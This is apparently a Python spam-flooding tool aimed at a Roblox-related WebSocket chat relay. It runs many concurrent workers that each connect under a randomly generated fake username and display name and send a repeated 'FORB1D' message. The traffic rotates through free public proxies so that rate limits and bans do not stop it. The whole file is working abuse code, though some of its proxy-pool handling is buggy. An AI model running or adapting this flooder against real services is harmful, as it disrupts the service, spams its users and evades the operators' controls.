import asyncio
import json
import os
import random
import sys
import time
import uuid
from urllib.parse import quote

import aiohttp
import websockets

# ===== CONFIG =====
MESSAGE = os.environ.get("NP_MESSAGE", "🟥🟥🟥 FORB1D 🟥🟥🟥")
WORKERS = int(os.environ.get("NP_WORKERS", "20"))
PROXY_LIST_URL = "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/all.txt"

SERVER_A = "wss://server1.vpacc1122.workers.dev/ws"
SERVER_B = "wss://server2-dot.guys30341.workers.dev/ws"
HEADERS = {"User-Agent": "Roblox/WinInet"}

DISPLAYS = [
    "🟥FORB1D🟥", "🚨FORB1D🚨", "⬛FORB1D⬛", "⚠️FORB1D⚠️",
    "🟨FORB1D🟨", "🔴FORB1D🔴", "FORB1D", "FORB1D!!", "FORBID",
]

# --- proxy pool ---
PROXIES = []
PROXY_LOCK = asyncio.Lock()


async def refresh_proxies():
    """Download + quick-test the free proxy list, update the pool."""
    async with aiohttp.ClientSession() as session:
        try:
            async with session.get(PROXY_LIST_URL, timeout=15) as r:
                text = await r.text()
        except Exception as e:
            print(f"[proxies] download failed: {e}", flush=True)
            return

    candidates = [
        line.strip() for line in text.splitlines()
        if line.strip() and not line.startswith("#")
    ]
    print(f"[proxies] downloaded {len(candidates)} candidates", flush=True)

    # quick HTTP check (use 50 random candidates to save time)
    random.shuffle(candidates)
    test_batch = candidates[:200]

    async def check(proxy_url):
        try:
            async with session.get(
                "https://api.ipify.org",
                proxy=proxy_url,
                timeout=aiohttp.ClientTimeout(total=4),
            ) as resp:
                if resp.status == 200:
                    return proxy_url
        except Exception:
            pass
        return None

    results = await asyncio.gather(*[check(p) for p in test_batch])
    alive = [p for p in results if p]

    async with PROXY_LOCK:
        PROXIES = alive
    print(f"[proxies] alive: {len(alive)}", flush=True)


async def get_proxy():
    async with PROXY_LOCK:
        return random.choice(PROXIES) if PROXIES else None


# --- identity generators (same as before) ---
_ADJ = ["dark","real","king","xd","itz","pro","ultra","shadow","crimson","frost","neon","cyber","nova","wild","iron","lazy","toxic","silent","happy","dead","cool","epic","mad","big","red","gold","evil","swift","vivid","rapid"]
_NOUN = ["tiger","wolf","ghost","blade","storm","fire","moon","star","night","knight","hunter","sniper","gamer","boss","raptor","ember","byte","void","zero","pixel","reaper","viper","hawk","skull","fox","bear","lion","panda","dragon","phoenix"]

def gen_username():
    s = random.randint(0, 6)
    if s == 0: return f"{random.choice(_ADJ)}{random.choice(_NOUN)}_{random.randint(100,99999)}"
    if s == 1: return f"xX_{random.choice(_ADJ).title()}{random.randint(10,9999)}_Xx"
    if s == 2: return f"{random.choice(_ADJ)}_{random.choice(_NOUN)}{random.randint(1,999)}"
    if s == 3:
        a = ''.join(random.choices("abcdefghijklmnopqrstuvwxyz", k=random.randint(4, 8)))
        return f"{a}{random.randint(10,99999)}"
    if s == 4:
        a = random.choice(_ADJ).replace('a','4').replace('e','3').replace('i','1').replace('o','0')
        return f"{a}_{random.choice(_NOUN)}{random.randint(1,99)}"
    if s == 5: return f"{random.choice(_ADJ).title()}{random.choice(_NOUN).title()}Xx"
    names = ["jake","alex","mike","john","lily","emma","sara","noah","maya","ryan"]
    return f"{random.choice(names)}{random.randint(10,9999)}"

def ws_url(username, job_id):
    base = SERVER_A if int(time.time() // 43200) % 2 == 0 else SERVER_B
    return f"{base}?username={quote(username)}&jobId={quote(job_id, safe='')}"


async def connect_ws(url, proxy=None):
    kwargs = dict(
        additional_headers=HEADERS,
        ping_interval=None,
        ping_timeout=None,
        open_timeout=6,
        close_timeout=1,
        max_size=2**20,
    )
    # websockets >= 15 auto-detects proxies; pass proxy explicitly only if we have one
    if proxy:
        kwargs["proxy"] = proxy
    try:
        return await websockets.connect(url, **kwargs)
    except TypeError:
        # older websockets without proxy kwarg
        kwargs.pop("proxy", None)
        return await websockets.connect(url, **kwargs)


STATS = {"ok": 0, "fail": 0, "t0": time.time()}


async def worker(worker_id):
    while True:
        username = gen_username()
        job_id = str(uuid.uuid4())
        display = random.choice(DISPLAYS)
        url = ws_url(username, job_id)
        proxy = await get_proxy()

        try:
            ws = await connect_ws(url, proxy)
            try:
                payload = json.dumps(
                    {
                        "message": MESSAGE,
                        "type": "send",
                        "jobId": job_id,
                        "recipient": "",
                        "displayName": display,
                    },
                    separators=(",", ":"),
                    ensure_ascii=False,
                )
                await ws.send(payload)
                STATS["ok"] += 1
            finally:
                try: await ws.close()
                except Exception: pass
        except Exception:
            STATS["fail"] += 1
            await asyncio.sleep(0.5)

        await asyncio.sleep(random.uniform(0.02, 0.08))


async def stats_loop():
    while True:
        await asyncio.sleep(5)
        el = time.time() - STATS["t0"]
        rate = STATS["ok"] / el if el > 0 else 0
        print(
            f"[stats] ok={STATS['ok']} fail={STATS['fail']} "
            f"{rate:.1f}/s ({rate*60:.0f}/min) | proxies={len(PROXIES)}",
            flush=True,
        )
        # refresh proxy pool every 10 minutes
        if time.time() % 600 < 6:
            asyncio.create_task(refresh_proxies())


async def main():
    print(f"[*] message={MESSAGE!r} workers={WORKERS}", flush=True)
    await refresh_proxies()

    workers = [asyncio.create_task(worker(i)) for i in range(WORKERS)]
    stats = asyncio.create_task(stats_loop())
    # periodic proxy refresh
    async def refresh_loop():
        while True:
            await asyncio.sleep(600)
            await refresh_proxies()
    asyncio.create_task(refresh_loop())

    try:
        await asyncio.gather(*workers)
    finally:
        stats.cancel()


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[*] stopped", flush=True)
        sys.exit(0)
